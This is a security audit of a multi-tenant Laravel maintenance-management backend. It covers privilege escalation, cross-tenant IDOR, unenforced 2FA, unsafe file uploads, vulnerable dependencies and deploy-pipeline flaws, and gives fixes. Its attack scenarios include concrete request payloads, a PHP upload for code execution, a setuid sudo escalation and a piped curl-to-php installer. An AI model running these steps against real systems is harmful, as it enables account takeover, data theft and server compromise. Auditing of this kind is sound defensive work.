# Security

## Summary

Tameer's backend has a sound skeleton: routes need Sanctum auth, a `current.site` middleware exists, a `HandlesSiteScoping`/`AuthorizesSiteAccess` pair of traits exists, queries are parameterised, and the password-reset flow is well built. The problem is that authorization is enforced **by convention, per controller, by hand**, and roughly a third of the controllers skip it. The most serious problems are these:

- **(a)** User management has no role hierarchy or tenant check. Any *company admin* can promote themselves to `super_admin`, or reset the super admin's email and password.
- **(b)** About 35 object endpoints in 8 controllers return or change any tenant's records by ID. These cover incidents, checklists, maintenance tasks, work-permit tasks, asset media, users and the companies export.
- **(c)** Several controllers have no permission middleware at all, so even `client_user`/`technician` accounts can use them.
- **(d)** 2FA is cosmetic: a full token is issued before the OTP is verified.
- **(e)** Tokens never expire and keep working after an account is suspended.
- **(f)** Uploaded files of any type are moved into the public web root under their original name.

The deploy pipeline and dependency set have known weaknesses. Most notably, PhpSpreadsheet 5.4.0 parses user-uploaded XLSX and has XXE and DoS advisories, and Laravel 10 is past its end of life.

**Overall rating: Poor.** Two Critical findings give full cross-tenant compromise to a low- or mid-privilege tenant user.

## Strengths

- **SQL injection resistance:** all user input reaches the database through Eloquent bindings. `App\Support\TranslatableSearch` whitelists identifiers with a regex and escapes LIKE wildcards (`Website/Backend/app/Support/TranslatableSearch.php:87-107`). No `orderBy`/`groupBy` takes a column name from the request; every `list()` call uses a literal `orderBy:`.
- **Password reset (link flow):** the reset token comes from `random_bytes(32)`, is stored as a hash, expires after 15 minutes and is single-use. The response is generic, so it does not reveal whether an email is registered. The reset URL is built from `config('app.frontend_url')`, not the Host header (`Website/Backend/app/Services/AuthService.php:221-241, 284-320`). OTPs come from `random_int` and are stored hashed.
- **Correct scoping in about 13 controllers:** Sites, Buildings, Floors, Units, Zones, Site SLAs, Assets, PPM plans, Work permits, Corrective and PPM work orders, Spare parts and Open PPMs consistently call `authorizeSiteAccessFor()` and `getSiteScopeCallback()`. The home, analytics and mobile dashboards resolve scope centrally (`Website/Backend/app/Support/HomeDashboardScope.php:42-80`). Work-permit asset attach checks that the assets belong to the same site.
- **No XSS sinks found:** there is no `{!! !!}` in any Blade or mail template, and no `dangerouslySetInnerHTML` in the frontend. Broadcast channels check ownership (`Website/Backend/routes/channels.php:17-37`) behind `auth:sanctum`.
- **Secrets kept out of git:** `.env` is ignored. The Firebase service account and Reverb secret come from env. The Android keystore is read from an untracked `key.properties`. The git history (3 commits) has no private keys or server credentials. No server-side code fetches user-controlled URLs (no SSRF sinks).

## Findings

### SEC-01 Company admin can make themselves super admin or take over any account (no role hierarchy or tenant check in user management)
- **Severity:** Critical
- **OWASP:** API5:2023 Broken Function Level Authorization; API1:2023 BOLA; A01:2021 Broken Access Control
- **Location:**
  - `Website/Backend/app/Http/Controllers/Dashboard/Users/UserController.php:195-219` (update)
  - `Website/Backend/app/Http/Requests/Dashboard/Users/UpdateUserRequest.php:16-18,34,44,45`
  - `Website/Backend/app/Services/UserService.php:249-253`
  - Also:
    - `UserController.php:140-159` (store)
    - `StoreUserRequest.php:28,41`
    - `UserController.php:608-631` (updateStatus/bulkActivate)
    - `UserController.php:224-282` (assignSites/removeSite)
    - `Website/Backend/app/Models/User.php:29-37,307-334` (current_site_id becomes a membership)
- **Problem:** The `admin` role (company admin) has `users.create`, `users.edit` and `users.activate` (`Website/Backend/app/Enums/PermissionEnum.php`, `forAdminRole()`).
  - `FormRequest::authorize()` returns `true`. `role` may be any value of `UserRoleEnum::all()`, including `super_admin`.
  - The target user is loaded with `findFirst(['id' => $id])`. There is no tenant check and no protection for super admins.
  - `updateUser()` writes `email`, `password`, `status` and `current_site_id`, then calls `syncRoles([$role])`.
  - `USERS_CHANGE_ROLE` is defined but never checked anywhere.
  - `Gate::before` grants every ability to `super_admin` (`Website/Backend/app/Providers/AuthServiceProvider.php:28-34`).
  - Setting `current_site_id` to another company's site triggers `User::booted()`, which adds a `site_memberships` row. `hasAccessToSite()` then trusts that membership.
- **Attack scenario:** The attacker is a company admin of tenant A, or anyone who has become one (see SEC-06).
  1. `PUT /api/v1/users/{own_id}` `{"role":"super_admin"}` gives full control of every tenant.
  2. Alternatively, `PUT /api/v1/users/{superadmin_id}` `{"email":"attacker@x","password":"..."}` followed by login takes over the platform owner's account.
  3. Alternatively, `PUT /api/v1/users/{own_id}` `{"current_site_id": <tenant B site>}` silently grants membership of tenant B, and every site-scoped endpoint then serves B's data.
  4. `POST /api/v1/users/bulk-activate` with arbitrary IDs rotates the passwords of other tenants' users. `PATCH users/{id}/status` suspends any user.
- **Evidence:**
  ```php
  // UpdateUserRequest.php
  public function authorize(): bool { return true; }
  'current_site_id' => ['sometimes','nullable','integer','exists:sites,id'],
  'password' => ['sometimes','nullable','string','min:8'],
  'role' => ['sometimes','nullable','string','in:' . implode(',', UserRoleEnum::all())],
  // UserService.php:249-252
  $user = $this->update($user, $data);
  if ($roleName) { $user->syncRoles([$roleName]); }
  ```
- **Fix:**
  - Add a `UserPolicy` (`view/update/delete/assignRole`) and call `$this->authorize()` in every UserController action.
  - Enforce tenancy: the target user must share a company with the actor, unless the actor is a super admin.
  - Enforce a role hierarchy: an actor may only assign roles strictly below their own. Only a super admin may touch `super_admin` users or assign that role. Check `users.change_role` for any `role` change.
  - Never accept `current_site_id` outside `site_ids` that the actor may grant.
  - Restrict `site_ids`/`company_id` to the actor's company. Validate with `Rule::in($actor->getAllowedSiteIds())`.
- **Effort:** M

### SEC-02 Cross-tenant IDOR: object endpoints load records by ID with no site or company scoping
- **Severity:** Critical
- **OWASP:** API1:2023 Broken Object Level Authorization; A01:2021
- **Location (examples; about 35 endpoints in 8 controllers):**
  - `Website/Backend/app/Http/Controllers/Dashboard/Incidents/IncidentController.php:196-209` (show), `:212-236` (update), `:239-250` (destroy); `.../Incidents/IncidentMediaController.php:25-31`
  - `Website/Backend/app/Http/Controllers/Dashboard/Checklists/ChecklistController.php:313-327` (show), `:333-357` (update), `:408-420` (destroy), `:228-275` (export, no site scope at all)
  - `Website/Backend/app/Http/Controllers/Dashboard/MaintenanceTasks/MaintenanceTaskController.php:70-158`; `.../WorkPermitTasks/WorkPermitTaskController.php:76-160` (index lists every tenant's tasks)
  - `Website/Backend/app/Http/Controllers/Dashboard/Assets/AssetMediaController.php:29-148` (index lists all tenants' asset media; show, update and destroy work on any ID; store accepts any `asset_id`)
  - Further cases:
    - `Website/Backend/app/Http/Controllers/Dashboard/Users/UserController.php:164-190` (show: PII and recent activity of any user)
    - `UserController.php:645-660` (`technicians?site_id=`/`work_order_id=` not authorized)
    - `UserController.php:245-261` (assign-departments)
    - `Website/Backend/app/Http/Controllers/Dashboard/PpmPlans/PpmPlanController.php:380-421` (getTechnicians)
    - `Website/Backend/app/Http/Controllers/Dashboard/Companies/CompanyController.php:94-125` (`GET companies/export` exports every company; no permission and no scope)
- **Problem:** These actions call `$service->findFirst(['id' => $id])` and act on the result. There is no global scope, no `authorizeSiteAccessFor()` and no policy. For comparison, the sibling controllers listed under Strengths do it correctly. The permissions that are required are held by low roles. `client_user` and `technician` have `incidents.view_details` and `incidents.edit`. Checklists, maintenance tasks, asset media and `companies/export` need no permission at all (see SEC-03).
- **Attack scenario:**
  1. A `client_user` of tenant A logs in and loops `GET /api/v1/incidents/1..N`. They read every tenant's safety incidents, with description, reporter and media URLs. They then `PUT /api/v1/incidents/{id}` to change status or severity, or append media via `POST incidents/{id}/media`.
  2. A technician sends `DELETE /api/v1/checklists/{id}` and `DELETE /api/v1/maintenance-tasks/{id}` for IDs belonging to tenant B, which wipes B's PPM checklists.
  3. Any user calls `GET /api/v1/companies/export` and downloads the full customer list: contact emails, phones, quotas and counts.
  4. A site manager calls `GET /api/v1/users/{id}` for any ID and harvests every tenant's staff emails and phone numbers.
- **Evidence:**
  ```php
  // IncidentController.php:196-208 (no site check before returning)
  $incident = $this->incidentService->findFirst(['id' => $id], null, true);
  if (! $incident) { return $this->showMessage('Incident not found', 404); }
  $this->incidentService->loadRelations($incident, ['reportedBy', 'site', 'media']);
  return IncidentResource::make($incident);
  // ChecklistController.php:259-266 export query: only request filters, no site scope
  $query = Checklist::query();
  foreach (['category_id','asset_id','frequency','site_id'] as $attribute) { ... }
  ```
- **Fix:**
  - Make scoping structural rather than per action. Add a `BelongsToSite` global scope (or a `scopeVisibleTo(User)`) on site-owned models: Incident, Checklist, WorkPermit, PpmPlan, WorkOrder, Asset, and child models through their parent.
  - Register Policies and use `authorizeResource()` in constructors.
  - For child models (MaintenanceTask→Checklist, WorkPermitTask→WorkPermit, AssetMedia→Asset, IncidentMedia→Incident), authorize the parent's `site_id`.
  - Add a feature test per resource of the form "user of company A gets 403/404 on company B's object".
- **Effort:** L

### SEC-03 Controllers with no function-level (permission) checks; global reference data writable by any user
- **Severity:** High
- **OWASP:** API5:2023 BFLA; A01:2021
- **Location:**
  - These constructors register no `permission:` middleware:
    - `Website/Backend/app/Http/Controllers/Dashboard/Assets/AssetMediaController.php:21-24`
    - `.../Checklists/ChecklistController.php:35-41`
    - `.../MaintenanceTasks/MaintenanceTaskController.php:27-33`
    - `.../ChecklistTaskGroups/ChecklistTaskGroupController.php:15-18`
    - `.../Assets/AssetCategoryController.php:21-24`
    - `.../Buildings/BuildingController.php:25-33`, Floors, Units, Zones, SiteServiceSla (same pattern)
  - `UserController.php:40-48` lists no middleware for `assignDepartments`.
  - `CompanyController.php:31-35` does not cover `export`.
- **Problem:** Route groups only require `auth:sanctum` and `current.site` (`Website/Backend/routes/api/v1/api.php:97-123`), so role enforcement lives entirely in controller constructors. Where those are missing, every role can create, update and delete.
  - Asset categories and checklist task groups are *global* catalogues shared by all tenants. A `client_user` can rename or delete them for everyone.
  - Buildings, floors, units, zones and SLAs are tenant-scoped but have no role check. A client user can delete their own site's floors and units.
  - `assign-departments` lets any user change any user's departments. Department membership drives corrective-work-order visibility (`Website/Backend/app/Support/CorrectiveWorkOrderDepartmentScope.php`).
- **Attack scenario:**
  1. A technician sends `DELETE /api/v1/asset-categories/{id}` and breaks asset classification for every tenant.
  2. A technician sends `POST /api/v1/users/{self}/assign-departments` `{"department_ids":[1,2,3,...]}` and gains visibility of all departments' corrective work orders.
  3. A client user sends `DELETE /api/v1/floors/{id}` within their own site.
- **Evidence:**
  ```php
  // AssetCategoryController.php:21-24
  public function __construct(private AssetCategoryService $assetCategoryService) {}
  // UserController.php:45 — assignSites/removeSite are covered, assignDepartments is not
  $this->middleware('permission:'.PermissionEnum::USERS_ASSIGN_TO_SITE)->only(['assignSites', 'removeSite']);
  ```
- **Fix:**
  - Default-deny: add a test that fails when any controller action under `routes/api` lacks an explicit permission or policy. For example, iterate `Route::getRoutes()` and assert that middleware contains `permission:` or that the controller uses `authorizeResource`.
  - Limit global catalogues to `super_admin`.
- **Effort:** M

### SEC-04 Arbitrary file upload is published into the web root under its original name and extension, at predictable public URLs
- **Severity:** High (Critical if the web server executes PHP under `/storage`, see Needs confirmation)
- **OWASP:** A04:2021 Insecure Design; A05:2021 Security Misconfiguration; API8:2023
- **Location:**
  - `Website/Backend/app/Http/Controllers/Website/General/Media/MediaController.php:17-45` (validation is only `file|max:20480`)
  - `Website/Backend/app/Services/MediaService.php:35-39,101-118` (keeps the original filename; move keeps the basename)
  - `Website/Backend/app/Services/AssetMediaService.php:61-63`
  - `Website/Backend/app/Http/Controllers/Dashboard/Incidents/IncidentController.php:361-403`
  - `Website/Backend/app/Services/WorkOrderPhotoAttachmentService.php:27-48`
  - `Website/Backend/config/filesystems.php` (`public` disk, `public/storage` symlink)
- **Problem:**
  - Any authenticated user can upload any file type (`.html`, `.svg`, `.php`, `.phtml`, ...).
  - When the file is attached to an asset, incident or work order, it is copied to `storage/app/public/{assets|incidents|work-orders}/{id}/{original-name}` and served at `https://<api-host>/storage/...`. There is no authentication, no `Content-Disposition` and no extension allow-list.
  - The paths are predictable: sequential ID plus the user's filename.
  - `Storage::put` overwrites a file that already has the same name in that folder.
  - Combined with SEC-02/03 (asset-media accepts any `asset_id`), anyone can plant files in any tenant's folder or overwrite their images.
- **Attack scenario:**
  1. A technician sends `POST /api/v1/media/upload` with `x.html` (or `x.svg`) containing JS. The response returns a tmp path.
  2. The technician sends `POST /api/v1/asset-media` `{"asset_id":<any>,"file_url":"<tmp path>"}`.
  3. `https://api-host/storage/assets/<id>/x.html` now serves attacker-controlled active content from the company's API domain. This enables phishing or credential capture on a trusted origin, and the link can be shared in work orders.
  4. If nginx/Apache hands `*.php` under `public/` to PHP-FPM (the Laravel 10 docs' default `location ~ \.php$` does), uploading `x.php` gives remote code execution as the web user. The `.env` with DB, Reverb and Firebase secrets is then exposed.
  5. Separately, anyone can fetch incident photos without authentication by enumerating IDs and common names (`IMG_0001.jpg`).
- **Evidence:**
  ```php
  // MediaController.php:21-24
  $request->validate(['file' => ['required', 'file', 'max:20480']]);
  // MediaService.php:37-39 / 110-114
  $originalName = self::cleanFileName($file->getClientOriginalName());
  return $file->storeAs('/'.$randomString, $originalName, ['disk' => $disk]);
  if ($folder) { $name = $folder.'/'.basename($name); }
  Storage::disk($toDisk)->put($name, $contents);
  ```
- **Fix:**
  - Validate with `mimes:jpg,jpeg,png,webp,pdf` plus `mimetypes:` and re-encode images.
  - Store under a server-generated name (`Str::uuid().'.'.$guessedExtension`) on a **private** disk.
  - Serve through an authorized controller (policy on the parent record) with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`, or use short-lived signed URLs.
  - In nginx, deny script execution under `/storage` (`location ^~ /storage/ { location ~ \.php$ { deny all; } }`) and only route `index.php` to FPM.
- **Effort:** M

### SEC-05 Two-factor authentication is not enforced server-side, and the OTP has no attempt limit
- **Severity:** High
- **OWASP:** A07:2021 Identification and Authentication Failures; API2:2023 Broken Authentication
- **Location:** `Website/Backend/app/Services/AuthService.php:97-117,159-190`; `Website/Backend/app/Http/Controllers/Website/Auth/AuthController.php:86-91`; `Website/Backend/routes/api/v1/api.php:105-106`
- **Problem:**
  - When the company requires 2FA, `login()` still issues a fully privileged Sanctum token. It only sets `two_factor_verified_at = null` and emails a code.
  - No middleware ever reads `two_factor_verified_at`. Repo-wide grep finds it only in `AuthController::securityOverview` and `UserResource`. Every API route therefore accepts the token whether or not 2FA passed.
  - The OTP itself is 6 digits, lasts 10 minutes and has no failed-attempt counter. Authenticated users get 1000 requests per minute (`Website/Backend/app/Providers/RouteServiceProvider.php:40-43`), and `/2fa/send` can be called again without limit.
- **Attack scenario:** The attacker has a phished password for a site manager or company admin of a company with "2FA required".
  1. `POST /api/v1/auth/login` returns a token with `two_factor_required: true`.
  2. The attacker skips `/2fa/verify` and calls `GET /api/v1/users`, `PUT /api/v1/users/{id}`, and so on directly. Only the SPA honours the flag.
- **Evidence:**
  ```php
  // AuthService.php:100-109
  $user->forceFill(['two_factor_verified_at' => $twoFactorRequired ? null : now(), ...])->save();
  $token = $user->createToken('auth-token', [ValidateLicenseKey::LICENSED_ABILITY])->plainTextToken;
  if ($twoFactorRequired) { $this->sendTwoFactorCode($user); }
  ```
- **Fix:**
  - When 2FA is required, issue a token whose only ability is `2fa-pending`. Add middleware (`EnsureTwoFactorVerified`) to every protected group that rejects tokens lacking `two_factor_verified`.
  - After a successful verify, swap the token for a full one.
  - Allow at most 5 attempts per code (then invalidate it), and throttle `/2fa/send` and `/2fa/verify` (`throttle:5,1` keyed on user).
  - Store 2FA state per token, not per user, so a second device cannot ride on the first device's verification.
- **Effort:** M

### SEC-06 Self-registration lets the registrant choose any role, including `admin` or `super_admin`, at any tenant's site
- **Severity:** High
- **OWASP:** API6:2023 Unrestricted Access to Sensitive Business Flows; A04:2021 Insecure Design; mass assignment (API3:2023)
- **Location:**
  - `Website/Backend/app/Http/Requests/Website/Auth/RegisterRequest.php:27,33`
  - `Website/Backend/app/Services/AuthService.php:329-352`
  - `Website/Backend/routes/api/v1/api.php:50-52` (public `GET auth/sites` and `POST auth/register`)
  - `Website/Backend/app/Http/Controllers/Dashboard/Users/UserController.php:95-97` (super admins hidden from lists)
- **Problem:**
  - `POST /api/v1/auth/register` accepts `role` from `UserRoleEnum::all()` and `site_id` of any site, and calls `$user->assignRole($data['role'])`.
  - The account starts INACTIVE, but approval (`bulk-activate`/`status`) only flips the status. Nothing resets the self-chosen role.
  - Leaders are only notified for technicians. Users with role `super_admin` never appear in any user list, so an approver cannot even see what they are activating.
  - Activating such an account directly yields an `admin` or `super_admin`. A self-registered `admin` then reaches super admin through SEC-01.
- **Attack scenario:**
  1. The attacker reads `GET /api/v1/auth/sites`, which is unauthenticated and lists every tenant's active sites and site-manager names (SEC-15), and picks the target company's site.
  2. The attacker sends `POST /api/v1/auth/register` `{"site_id":X,"role":"admin",...}`.
  3. A busy approver bulk-activates pending registrations. The attacker is now a company admin and applies SEC-01.
- **Evidence:**
  ```php
  'role' => ['sometimes', 'string', 'in:' . implode(',', UserRoleEnum::all())],   // RegisterRequest.php:33
  if (isset($data['role'])) { $user->assignRole($data['role']); }                  // AuthService.php:350-352
  ```
- **Fix:**
  - Remove `role` from the public registration request and always assign `technician` (or `client_user`) server-side.
  - Show the requested role explicitly in the approval UI. Require the `users.change_role` permission and the hierarchy check from SEC-01 to grant anything higher.
- **Effort:** S

### SEC-07 Tokens never expire and are not revoked on suspension, deactivation, password change or reset; client-side storage is weak
- **Severity:** High
- **OWASP:** A07:2021; API2:2023
- **Location:**
  - `Website/Backend/config/sanctum.php:49` (`'expiration' => null`)
  - `Website/Backend/app/Http/Controllers/Website/Auth/AuthController.php:126-144` (changePassword)
  - `Website/Backend/app/Services/AuthService.php:305-309` (reset)
  - `Website/Backend/app/Http/Controllers/Dashboard/Users/UserController.php:608-618` (updateStatus)
  - `Website/Backend/app/Http/Middleware/EnsureCurrentSiteSet.php:19-48` (checks site only, never `status`)
  - `Website/Frontend/src/dashboard/auth/hooks/auth.hooks.ts:16`
  - `Website/Frontend/src/core/api/API.ts:14`
  - `Mobile App/tameer_client/lib/domain/gateways/local/local_gateway.dart:64`
- **Problem:**
  - `users.status` is only checked inside `AuthService::login()`. Setting a user to SUSPENDED or INACTIVE leaves every issued token valid forever.
  - Changing or resetting a password does not delete other tokens.
  - The SPA keeps the bearer token in `localStorage`, readable by any XSS. The Flutter app keeps it in `SharedPreferences`, which is plaintext and covered by Android backups, even though `flutter_secure_storage` is already a dependency (`pubspec.yaml:36`).
  - `PUT /auth/profile` changes the account email without asking for the current password. A stolen token can therefore be turned into a permanent takeover through forgot-password.
- **Attack scenario:**
  1. A technician is dismissed and an admin sets their status to "Suspended".
  2. Their phone still holds a token, which keeps working for reads, closing work orders and pulling incident data indefinitely.
  3. Likewise, a token lifted from `localStorage` survives the victim's password change.
- **Evidence:**
  ```php
  'expiration' => null,                                     // sanctum.php:49
  $user->password = (string) $data['password']; $user->save(); // AuthController.php:138-139, no tokens()->delete()
  ```
- **Fix:**
  - Set `sanctum.expiration` (for example 8–24h for web) and add refresh or re-login. Prune expired tokens with `sanctum:prune-expired`.
  - Add `EnsureUserIsActive` middleware to all authenticated groups.
  - Call `$user->tokens()->delete()` on suspend, deactivate and password reset, and delete all tokens except the current one on password change.
  - Require `current_password` to change email.
  - Use `flutter_secure_storage` on mobile.
  - For the SPA, prefer Sanctum cookie (stateful) auth with an HttpOnly cookie, or at least short-lived tokens plus a strict CSP.
- **Effort:** M

### SEC-08 Cross-tenant writes through user-supplied `site_id`/`company_id` on import, create and update
- **Severity:** High
- **OWASP:** API1:2023 BOLA; API3:2023 Broken Object Property Level Authorization; A01:2021
- **Location:**
  - `Website/Backend/app/Http/Controllers/Dashboard/Assets/AssetController.php:452-461` (import)
  - `Website/Backend/app/Http/Controllers/Dashboard/Buildings/BuildingController.php:51-65`
  - `Website/Backend/app/Http/Controllers/Dashboard/PpmPlans/PpmPlanController.php:355-366`
  - `Website/Backend/app/Http/Controllers/Dashboard/Incidents/IncidentController.php:104-116` (store keeps request `site_id` and `reported_by_id`), `:280-296` (import)
  - `Website/Backend/app/Http/Controllers/Dashboard/Sites/SiteController.php:372-398` (import `company_id`), `:406-415` (store `company_id`)
  - `AssetController.php:360-363` and `Website/Backend/app/Http/Controllers/Dashboard/WorkOrders/CorrectiveWorkOrderController.php:219-221` (company admin may set any `site_id`)
  - Floors, Units, Checklists and WorkPermits imports follow the same pattern. All `Import*Request::authorize()` return `true` and validate only `exists:sites,id`.
- **Problem:** The import controllers pass `site_id`/`company_id` from the form straight into the queued job. Nothing checks `Gate::authorize('access-site', ...)` or whether the company belongs to the actor. `IncidentController::store` never calls `setSiteIdForCreate()`, unlike the other controllers. Company admins can move assets and work orders to any site.
- **Attack scenario:**
  1. A site manager of tenant A (has `assets.import_bulk`) sends `POST /api/v1/assets/import` with `site_id=<tenant B site>` and a spreadsheet, injecting hundreds of bogus assets into a competitor's register.
  2. A client user sends `POST /api/v1/incidents` `{"site_id":<B>,"reported_by_id":<B's manager>,...}`. This creates fake critical incidents in tenant B and `notifySiteSupervisors()` emails and pushes B's staff, which enables phishing from a trusted sender.
  3. A company admin sends `POST /api/v1/sites` `{"company_id":<B>}` and consumes B's site quota.
- **Evidence:**
  ```php
  // AssetController.php:456-461
  $siteId = $request->validated('site_id');
  if ($siteId === null && $user && ! $user->isSuperAdminOrCompanyAdmin()) { $siteId = $user->current_site_id; }
  $options = array_filter(['site_id' => $siteId]);   // never authorized
  ```
- **Fix:**
  - Centralise in `HandlesSiteScoping`: add `resolveAuthorizedSiteId(?int $requested)`, which runs `Gate::authorize('access-site', $id)` and falls back to `current_site_id`. Use it in every import and store.
  - Check that `company_id` equals the actor's company for non-super admins.
  - Remove `reported_by_id`/`created_by` from client-writable fields.
- **Effort:** M

### SEC-09 Default super-admin credentials: fixed email and trivial password, used by the production bootstrap command
- **Severity:** High
- **OWASP:** A07:2021 (default credentials); A05:2021
- **Location:**
  - `Website/Backend/app/Console/Commands/SeedSuperAdmin.php:24,38,46`
  - `Website/Backend/database/seeders/UserSeeder.php:42,56,71,89,105,119,134,149,164,179,189-196`
  - `Website/Backend/database/factories/UserFactory.php:35`
- **Problem:**
  - `php artisan seed:super-admin` is the documented way to bootstrap roles plus the first super admin. It creates the super admin with a predictable `superadmin@<product-domain>` email and a trivial dictionary password (redacted), and prints both to the console.
  - Nothing forces a change on first login.
  - `UserSeeder` creates one account per role with the same password.
  - Login has no lockout (SEC-14). Combined with the email the seeder sets, this is a one-request takeover if the password was never rotated.
- **Attack scenario:** The attacker sends `POST /api/v1/auth/login` with the seeded super-admin email and the well-known password and gets a super-admin token for every tenant.
- **Evidence:** `'password' => Hash::make(<trivial literal, redacted>)` at `SeedSuperAdmin.php:38`; `$this->line('  Password: <redacted>')` at `SeedSuperAdmin.php:46`.
- **Fix:**
  - Take the email and password from command options or prompt (`$this->secret()`). Refuse weak passwords and set a `must_change_password` flag.
  - Guard `UserSeeder` with `app()->environment('local','testing')`.
  - Rotate the production super-admin password now (see Needs confirmation).
- **Effort:** S

### SEC-10 Known-vulnerable dependencies (PhpSpreadsheet XXE/DoS reachable from user imports; Laravel 10 is past end of life)
- **Severity:** High
- **OWASP:** A06:2021 Vulnerable and Outdated Components; API8:2023
- **Location:** `Website/Backend/composer.lock`, `Website/Frontend/package-lock.json`, `Website/Backend/package-lock.json`. The reachable sinks are `Website/Backend/app/Imports/Concerns/ReadsImportSpreadsheet.php:17,47` and `Website/Backend/app/Imports/*TemplateImport.php` (`IOFactory::load` of uploaded files).
- **Problem:** `composer audit --locked` reports 71 advisories across 13 packages, and `npm audit` reports 31 (Frontend) and 12 (Backend). The most relevant:

  | Package | Installed | Advisory (examples) | Fixed in | Reachable? |
  |---|---|---|---|---|
  | phpoffice/phpspreadsheet | 5.4.0 | CVE-2026-108358 / -108357 XmlScanner bypass gives XXE (high); CVE-2026-40902/-40863/-59933/-59932/-108359 CPU and memory DoS (high); CVE-2026-34084 IOFactory::load SSRF/RCE when the filename is user-controlled (critical) | >5.9.0 (latest 5.x) | **Yes**: every import parses user-uploaded XLSX. 34084 is likely *not* reachable because the path is server-generated |
  | laravel/framework | v10.50.0 | CVE-2026-114509 TokenGuard auth bypass (critical; affects the `token` driver); CRLF in `email` rule (GHSA-5vg9-5847-vvmq, high; 10.x listed as affected, no 10.x fix) | 10.50.4 for 114509; others only in 12.x/13.x | 114509 probably **not** reachable (only `web` and `sanctum` guards). The email-rule CRLF is relevant because `email` validation feeds mail recipients |
  | symfony/mime / mailer | 6.4.32 / 6.4.31 | CVE-2026-45067 CRLF/SMTP command injection (high); CVE-2026-45070; CVE-2026-45068 | 6.4.40+ | Possibly (user-controlled emails are mailed) |
  | guzzlehttp/guzzle / psr7 | 7.10.0 / 2.8.0 | CVE-2026-69246 host-check bypass (high); CRLF/host confusion (medium, several) | 7.15.2 / 2.12.3 | Low (no user-controlled URLs) |
  | phpseclib/phpseclib | 3.0.49 | CVE-2026-32935 padding oracle (high); CVE-2026-44167 ASN.1 DoS (high) | 3.0.58 | Indirect (google/apiclient) |
  | league/commonmark | 2.8.0 | several DoS/XSS (high) | 2.10.x | Unlikely (not used for user content) |
  | axios (FE) | 1.13.5 | prototype-pollution auth bypass, NO_PROXY SSRF (high) | ≥1.15.1 | Browser-side, low |
  | react-router / -dom (FE) | 7.13.0 | XSS in RSC redirect, DoS (high) | ≥7.14.2 | Low (no RSC) |
  | vite (FE 7.3.1, BE 5.4.21) | | dev-server file read/traversal (high) | 7.3.2+ / 8.x | Dev only |
  | seroval, shell-quote (FE, transitive) | 1.5.2 / 1.8.3 | critical | latest | Transitive (solid-js, launch-editor) |
  | zod, i18next-http-backend, moment (FE direct) | 4.3.6 / 3.0.2 / 2.30.1 | DoS / path traversal | 4.6.6 / 4.0.4 / 2.31.0 | Low |

  Laravel 10 security support ended in February 2025, so future framework fixes will not reach 10.x. `laravel/horizon` and `laravel/reverb` are constrained to `"*"` (`Website/Backend/composer.json`).
- **Attack scenario:** A site manager with `assets.import_bulk` uploads a crafted XLSX whose XML uses the ISO-2022 / double-encoding XmlScanner bypass. Depending on libxml options this gives local file read (`.env`) or memory and CPU exhaustion of the queue worker. A 10 MB XLSX that declares millions of rows pins the worker (DoS).
- **Fix:**
  - `composer update phpoffice/phpspreadsheet symfony/* guzzlehttp/* phpseclib/phpseclib league/commonmark`.
  - Plan the upgrade to Laravel 11/12.
  - Pin `horizon`/`reverb` to minor ranges.
  - Run `npm audit fix` and bump `axios`, `react-router(-dom)`, `vite`, `zod`, `i18next-http-backend` and `moment`.
  - Add `composer audit` and `npm audit --omit=dev` to CI.
  - For imports, use `IOFactory::createReader('Xlsx')` explicitly (never auto-detect ODS/Gnumeric/XML), `setReadDataOnly(true)`, a row cap, and a ReadFilter.
- **Effort:** M (dependency bumps); L (Laravel major upgrade)

### SEC-11 Deploy pipeline: host-key checking disabled, root-equivalent sudo rules, key lines printed to CI logs
- **Severity:** Medium
- **OWASP:** A08:2021 Software and Data Integrity Failures; A05:2021
- **Location:** `Website/Backend/bitbucket-pipelines.yml:5-9,25,49,51-53,57,70,94`
- **Problem:**
  - `ssh-keyscan ... || true` together with `-o StrictHostKeyChecking=no` trusts whatever host answers, so a DNS or route hijack of `$SSH_HOST` receives the deploy session.
  - The documented sudoers lines grant `NOPASSWD: /usr/bin/chown` and `/bin/chmod` with **any arguments**, which is root-equivalent (for example `sudo chmod u+s /bin/bash` or `sudo chown deploy /etc/sudoers`). Anyone holding the deploy key, or the Bitbucket variable, becomes root.
  - `head -1`/`tail -1` of the private key are echoed. If the secured variable is ever stored single-line (a common Bitbucket mistake, which the script itself works around), `head -1` prints the **whole private key**. Bitbucket masking does not apply to the base64-decoded form.
  - `curl getcomposer.org/installer | php` runs without checksum verification.
  - `git reset --hard origin/main` and `migrate --force` run with no maintenance mode or backup.
- **Attack scenario:** An attacker able to spoof the server's address answers the SSH connection. The pipeline accepts the unknown host key and sends commands to the attacker's host. Separately, a leaked deploy key gives root on the production host through the unrestricted chown/chmod sudo rules.
- **Evidence:**
  ```yaml
  - ssh-keyscan -H "$SSH_HOST" >> ~/.ssh/known_hosts || true
  - head -1 ~/.ssh/deploy_key
  - ssh -i ~/.ssh/deploy_key -o StrictHostKeyChecking=no -o BatchMode=yes "$SSH_USER@$SSH_HOST" ...
  #   $SSH_USER ALL=(ALL) NOPASSWD: /usr/bin/chown
  ```
- **Fix:**
  - Store the server's host key in a Bitbucket variable and write it to `known_hosts`, with `StrictHostKeyChecking=yes`.
  - Delete the key-printing lines, keeping only the fingerprint.
  - Restrict sudoers to exact commands (`/usr/bin/chown -R www-data\:www-data /var/www/app/storage`), or better, make the deploy user a member of `www-data` and drop sudo for chown/chmod.
  - Verify the Composer installer SHA-384.
  - Wrap the deploy in `php artisan down`/`up` and take a DB snapshot before `migrate --force`.
- **Effort:** S

### SEC-12 Company admins can raise their own licence quotas; licence middleware is a no-op
- **Severity:** Medium
- **OWASP:** API3:2023 Broken Object Property Level Authorization; API6:2023
- **Location:**
  - `Website/Backend/app/Http/Requests/Dashboard/Companies/UpdateCompanyRequest.php:26,44-46`
  - `Website/Backend/app/Http/Controllers/Dashboard/Companies/CompanyController.php:165-198`
  - `Website/Backend/app/Http/Middleware/ValidateLicenseKey.php:13-19`
- **Problem:**
  - `max_sites`, `max_assets`, `max_users` and `admin_id` are writable by any holder of `companies.configure_settings`, which the `admin` role has, for their own company. `CompanyQuotaService` enforces exactly these values.
  - The `license` middleware applied to login and every group simply calls `$next()`. `.env.example` says `APP_LICENSE_KEY` is "Required in production", which gives false assurance.
- **Attack scenario:** A tenant admin on a 50-user plan sends `PUT /api/v1/companies/{own}` `{"max_users":100000,"max_sites":1000}` and bypasses commercial limits.
- **Fix:**
  - Drop the quota fields from the request unless `isSuperAdmin()`.
  - Either implement the licence check (constant-time `hash_equals` against `config('app.license_key')`, ability check on tokens) or remove the middleware and the docs claiming it.
